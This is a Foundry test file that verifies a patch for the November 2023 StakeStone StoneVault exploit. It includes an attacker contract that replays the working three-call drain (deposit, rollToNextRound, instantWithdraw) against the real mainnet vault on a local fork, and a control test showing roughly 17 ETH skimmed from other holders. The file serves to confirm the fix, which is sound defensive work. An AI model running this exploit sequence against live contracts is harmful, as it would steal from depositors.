// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the StakeStone StoneVault ("RBalancer", Nov 2023) exploit.
//
// The fix (patch/fix.diff): in the share branch of instantWithdraw(), the ETH returned by
// StrategyController.forceWithdraw(ethAmount) is capped at ethAmount, the share-priced
// amount that was requested. Any realization surplus the strategies return stays in the
// AssetsVault for all STONE holders. The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/contracts/StoneVault.sol) compiled with the on-chain
// contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs.
//
// Run offline: _shared/run_poc.sh 2023-11-RBalancer_exp --match-path test/RBalancer_patch.sol -vv

interface IStoneVault {
    function deposit() external payable returns (uint256);
    function rollToNextRound() external;
    function instantWithdraw(uint256 _amount, uint256 _shares) external returns (uint256);
    function currentSharePrice() external returns (uint256);
    function roundPricePerShare(uint256) external view returns (uint256);
    function latestRoundID() external view returns (uint256);
    function withdrawableAmountInPast() external view returns (uint256);
    function assetsVault() external view returns (address);
    function strategyController() external view returns (address);
}

interface IAssetsVault {
    function getBalance() external view returns (uint256);
}

interface IStrategyController {
    function getAllStrategiesValue() external returns (uint256);
}

interface IStone {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

IStoneVault constant VAULT = IStoneVault(0xA62F9C5af106FeEE069F38dE51098D9d81B90572);
IStone constant STONE = IStone(0x7122985656e38BDC0302Db86685bb972b145bD3C);

/// The DeFiHackLabs attack from test/RBalancer_exp.sol (same three calls, same arguments),
/// moved into its own contract so it can run against both versions. Unlike the PoC it
/// checks that each call succeeds, so a silently failing call cannot look like a block.
contract RBalancerAttacker {
    uint256 constant DEPOSIT = 8600 ether;
    uint256 constant SHARES = 8_582_162_020_025_013_545_654;

    function run() external {
        (bool ok,) = address(VAULT).call{value: DEPOSIT}(abi.encodeWithSelector(bytes4(0xd0e30db0))); // deposit()
        require(ok, "deposit failed");
        (ok,) = address(VAULT).call(abi.encodeWithSelector(bytes4(0x5069fb57))); // rollToNextRound()
        require(ok, "rollToNextRound failed");
        STONE.approve(address(VAULT), type(uint256).max);
        (ok,) = address(VAULT).call(abi.encodeWithSelector(bytes4(0xb18f2e91), 0, SHARES)); // instantWithdraw(0, shares)
        require(ok, "instantWithdraw failed");
    }

    receive() external payable {}
}

contract RBalancerPatchTest is Test {
    uint256 constant DEPOSIT = 8600 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xa62f9c5af106feee069f38de51098d9d81b90572.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_523_440);
        vm.label(address(VAULT), "StoneVault");
        vm.label(address(STONE), "STONE");
    }

    function _applyPatch() internal {
        vm.etch(address(VAULT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// ETH backing the STONE that is not queued for withdrawal (the numerator of currentSharePrice()).
    function _vaultValue() internal returns (uint256) {
        return IAssetsVault(VAULT.assetsVault()).getBalance()
            + IStrategyController(VAULT.strategyController()).getAllStrategiesValue() - VAULT.withdrawableAmountInPast();
    }

    function _attack() internal returns (uint256 attackerEnd, uint256 valueBefore, uint256 valueAfter) {
        valueBefore = _vaultValue();
        RBalancerAttacker attacker = new RBalancerAttacker();
        vm.deal(address(attacker), DEPOSIT);
        attacker.run();
        attackerEnd = address(attacker).balance;
        assertEq(STONE.balanceOf(address(attacker)), 0, "all minted STONE redeemed");
        valueAfter = _vaultValue();
    }

    /// Control: on the original code the attacker gets back more than it deposited.
    function test_vulnerable_whaleSkimsRealizationSurplus() public {
        (uint256 attackerEnd, uint256 valueBefore, uint256 valueAfter) = _attack();
        emit log_named_decimal_uint("vulnerable: attacker ETH out (8600 in)", attackerEnd, 18);
        emit log_named_decimal_int("vulnerable: attacker profit", int256(attackerEnd) - int256(DEPOSIT), 18);
        emit log_named_decimal_uint("vulnerable: vault value before", valueBefore, 18);
        emit log_named_decimal_uint("vulnerable: vault value after", valueAfter, 18);
        assertGt(attackerEnd, DEPOSIT + 17 ether, "attacker profits ~17 ETH");
        assertLt(valueAfter + 17 ether, valueBefore, "the other STONE holders lose the skimmed ETH");
    }

    /// Same attack on the patched vault: the redemption is paid at the share price, the
    /// strategies' surplus stays in the vault, and the attacker ends below its deposit.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 attackerEnd, uint256 valueBefore, uint256 valueAfter) = _attack();
        emit log_named_decimal_uint("patched: attacker ETH out (8600 in)", attackerEnd, 18);
        emit log_named_decimal_int("patched: attacker profit", int256(attackerEnd) - int256(DEPOSIT), 18);
        emit log_named_decimal_uint("patched: vault value before", valueBefore, 18);
        emit log_named_decimal_uint("patched: vault value after", valueAfter, 18);
        assertLt(attackerEnd, DEPOSIT, "attacker must not profit");
        assertGe(valueAfter, valueBefore, "the other STONE holders lose nothing");
    }

    /// An honest redemption that needs the strategies is paid exactly the share-priced amount.
    function test_patched_strategyRedemptionPaysSharePrice() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 100 ether);
        vm.prank(alice);
        uint256 shares = VAULT.deposit{value: 100 ether}();
        VAULT.rollToNextRound(); // invests the idle ETH, as the keeper would

        uint256 cur = VAULT.currentSharePrice();
        uint256 round = VAULT.roundPricePerShare(VAULT.latestRoundID() - 1);
        uint256 expected = shares * (round < cur ? round : cur) / 1e18;
        uint256 idle = IAssetsVault(VAULT.assetsVault()).getBalance() - VAULT.withdrawableAmountInPast();
        assertGt(expected, idle, "this redemption goes through forceWithdraw");

        vm.prank(alice);
        uint256 paid = VAULT.instantWithdraw(0, shares);
        emit log_named_decimal_uint("alice shares", shares, 18);
        emit log_named_decimal_uint("alice paid", paid, 18);
        assertEq(paid, expected, "paid the share-priced amount");
        assertEq(alice.balance, expected, "ETH received");
        assertEq(STONE.balanceOf(alice), 0, "shares burned");
    }

    /// A small redemption from idle ETH is unchanged by the patch.
    function test_patched_idleRedemptionUnchanged() public {
        _applyPatch();
        address bob = makeAddr("bob");
        vm.deal(bob, 1 ether);
        vm.prank(bob);
        uint256 shares = VAULT.deposit{value: 1 ether}();

        uint256 cur = VAULT.currentSharePrice();
        uint256 round = VAULT.roundPricePerShare(VAULT.latestRoundID() - 1);
        uint256 expected = shares * (round < cur ? round : cur) / 1e18;

        vm.prank(bob);
        uint256 paid = VAULT.instantWithdraw(0, shares);
        assertEq(paid, expected, "idle path pays the share-priced amount");
        assertEq(bob.balance, expected);
    }
}
